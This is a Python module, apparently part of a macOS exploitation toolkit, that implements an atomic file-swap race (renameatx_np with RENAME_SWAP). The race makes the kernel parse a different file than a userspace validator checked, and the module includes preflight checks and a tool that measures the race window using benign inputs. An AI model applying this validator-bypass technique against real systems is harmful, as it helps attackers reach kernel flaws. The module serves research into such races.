"""METHODOLOGY §1 / §7 - beat a userspace validator, and measure it for free.

§1: the validator rejection is not a wall if the validator and the kernel read
the same attacker-controlled bytes twice. Two things make the race practical:

  * SWAP ATOMICALLY - renameatx_np(RENAME_SWAP) alternates which of two prebuilt
    files lives at a path, so every open sees one complete, self-consistent
    file. Hammering content with pwrite produces torn reads whose parse outcome
    is unattributable.
  * make the two files byte-identical in LENGTH and in every header the kernel
    reads first, or a desynchronised sequence of reads pairs one file's trailer
    with the other's metadata and produces a table that is NEITHER.

§7: measure reliability with TWO BENIGN inputs that differ only in an
observable property. A won race then shows up as a changed observation instead
of a crash: zero panics, one run, a hard number - and it doubles as independent
proof that the window exists, which stands even if someone disputes the bug.
"""
import ctypes, os, re, threading, time
from . import util

AT_FDCWD = -2
RENAME_SWAP = 0x0002


def _libc():
    return ctypes.CDLL("/usr/lib/libSystem.B.dylib", use_errno=True)


def swap(a, b):
    """renameatx_np(AT_FDCWD, a, AT_FDCWD, b, RENAME_SWAP)"""
    libc = _libc()
    fn = libc.renameatx_np
    fn.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_int,
                   ctypes.c_char_p, ctypes.c_uint]
    fn.restype = ctypes.c_int
    rc = fn(AT_FDCWD, a.encode(), AT_FDCWD, b.encode(), RENAME_SWAP)
    if rc != 0:
        raise OSError(ctypes.get_errno(), "renameatx_np(RENAME_SWAP) failed")
    return rc


def preflight(a, b, header_bytes=512, trailer_bytes=0, out=None):
    out = out or util.Out()
    out.head("race preflight (§1)")
    sa, sb = os.path.getsize(a), os.path.getsize(b)
    out.check(sa == sb, "both files are the same length", "%d vs %d" % (sa, sb))
    if sa != sb:
        out.rule("different lengths let the kernel pair one file's trailer with the "
                 "other's metadata and produce a table that is neither - which hangs "
                 "instead of firing. Pad them to equal size.")
    ba, bb = open(a, "rb").read(), open(b, "rb").read()
    n = min(len(ba), len(bb))
    diffs, start = [], None
    for i in range(n):
        if ba[i] != bb[i]:
            if start is None:
                start = i
        elif start is not None:
            diffs.append((start, i))
            start = None
    if start is not None:
        diffs.append((start, n))
    out.kv("differing byte ranges", len(diffs))
    for s, e in diffs[:12]:
        print("    [%d, %d)  %d bytes" % (s, e, e - s))
    if header_bytes:
        head_diff = [d for d in diffs if d[0] < header_bytes]
        out.check(not head_diff,
                  "first %d bytes identical (the structure you declared the parser "
                  "reads first)" % header_bytes,
                  "" if not head_diff else
                  "%d differing range(s) there" % len(head_diff))
    if trailer_bytes:
        edge = min(len(ba), len(bb)) - trailer_bytes
        tail_diff = [d for d in diffs if d[1] > edge]
        out.check(not tail_diff,
                  "last %d bytes identical (a header copy, "
                  "a footer, a superblock copy)" % trailer_bytes,
                  "" if not tail_diff else
                  "%d differing range(s) there" % len(tail_diff))
    if not header_bytes and not trailer_bytes:
        out.warn("no --header-bytes/--trailer-bytes given: name the structure the "
                 "kernel reads FIRST and check it is identical in both files, or a "
                 "desynchronised read sequence yields a table that is NEITHER (§1).")
    try:
        swap(a, b); swap(a, b)
        out.check(True, "renameatx_np(RENAME_SWAP) works on these paths",
                  "swapped twice, back to the original arrangement")
    except OSError as e:
        out.check(False, "renameatx_np(RENAME_SWAP)", str(e))
    return out


def measure(a, b, target, observe_cmd, win_re, attempts=100, benign_only=False,
            cleanup_cmd=None, log=None, out=None):
    """§7: race two BENIGN inputs and count observable wins. No crash expected."""
    out = out or util.Out()
    if not benign_only:
        out.head("refused")
        out.rule("pass --benign-only to confirm BOTH inputs are benign. This command "
                 "measures the window, it does not fire the bug: a crash here destroys "
                 "the measurement run and the reboot clears anything under TMPDIR (§6).")
        return out

    out.head("race measurement (§7)")
    out.kv("A / B", "%s  <->  %s" % (os.path.basename(a), os.path.basename(b)))
    out.kv("path under race", target)
    out.kv("observe", observe_cmd)
    out.kv("win regex", win_re)
    rx = re.compile(win_re)
    stop = threading.Event()
    swaps = [0]

    def swapper():
        while not stop.is_set():
            try:
                swap(a, b)
                swaps[0] += 1
            except OSError:
                time.sleep(0.001)

    t = threading.Thread(target=swapper, daemon=True)
    t.start()
    wins = attached = rejected = other = 0
    logf = open(log, "a") if log else None
    try:
        for i in range(attempts):
            cmd = observe_cmd.replace("{img}", target).replace("{in}", target)
            rc, so, se = util.run(cmd, shell=True, timeout=120)
            blob = so + se
            if rc == 0:
                attached += 1
                if rx.search(blob):
                    wins += 1
            elif re.search(r"corrupt|invalid|failed|refus", blob, re.I):
                rejected += 1
            else:
                other += 1
            if cleanup_cmd:
                util.run(cleanup_cmd.replace("{img}", target), shell=True, timeout=120)
            line = ("attempt=%d rc=%d win=%s %s" %
                    (i + 1, rc, bool(rx.search(blob)), blob.strip().splitlines()[:1]))
            if logf:
                logf.write(line + "\n"); logf.flush()
            if (i + 1) % 10 == 0:
                print("  %3d/%d  attached=%d wins=%d rejected=%d other=%d"
                      % (i + 1, attempts, attached, wins, rejected, other))
    finally:
        stop.set()
        if logf:
            logf.close()

    out.head("RESULT")
    print("  attempts=%d attached=%d rejected_by_userspace=%d WINS=%d other=%d  (%.0f%%)"
          % (attempts, attached, rejected, wins, other,
             100.0 * wins / attempts if attempts else 0))
    out.kv("swaps performed", swaps[0])
    out.rule("this is the WINDOW's rate with two valid inputs. The exploit's rate is "
             "LOWER and DERIVED, not measured: the malicious input is normally invalid, "
             "so the validator rejects the attempts where it sees that file - roughly "
             "P(validator sees benign) x %.2f. Say which part is derived (§7)."
             % (1.0 * wins / attempts if attempts else 0))
    out.rule("keep this number: it also proves the window exists independently of any "
             "defect, because the kernel demonstrably parsed a different input than "
             "userspace validated.")
    if log:
        out.kv("durable log", log)
    else:
        out.warn("no --log given: the reboot your eventual win causes will clear "
                 "anything under TMPDIR, and you cannot quote a reliability figure "
                 "without spending more reboots (§6).")
    return out
